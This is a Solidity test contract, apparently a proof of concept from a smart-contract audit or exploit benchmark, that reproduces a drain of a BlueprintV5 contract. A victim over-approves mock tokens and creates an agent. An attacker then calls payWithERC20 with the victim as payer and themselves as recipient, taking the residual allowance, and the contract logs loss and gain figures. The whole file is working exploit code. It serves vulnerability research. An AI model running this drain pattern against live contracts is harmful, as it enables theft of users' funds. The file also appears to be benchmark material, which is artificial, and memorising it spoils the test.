// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        uint256 initialBalance = 1000 ether;
        uint256 createCost = 100 ether;
        uint256 residual = initialBalance - createCost;

        // Normal deployment setup: enable token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), createCost);

        // Victim funds wallet and approves BlueprintV5 for more than needed.
        mockToken.mint(victim, initialBalance);
        vm.prank(victim);
        mockToken.approve(address(blueprint), initialBalance);

        // Victim legitimately creates an agent, consuming part of the allowance.
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://app.crestal.network",
            address(mockToken)
        );

        require(mockToken.balanceOf(victim) == residual, "victim did not pay expected cost");
        require(mockToken.allowance(victim, address(blueprint)) == residual, "unexpected residual allowance");

        // Attacker drains the residual allowance to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), residual, victim, attacker);

        require(mockToken.balanceOf(attacker) == residual, "attacker did not receive drained funds");
        require(mockToken.balanceOf(victim) == 0, "victim was not fully drained");

        _impact("victim_loss", residual);
        _impact("attacker_gain", residual);
        _impact("funds_at_risk", residual);
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
    }
}
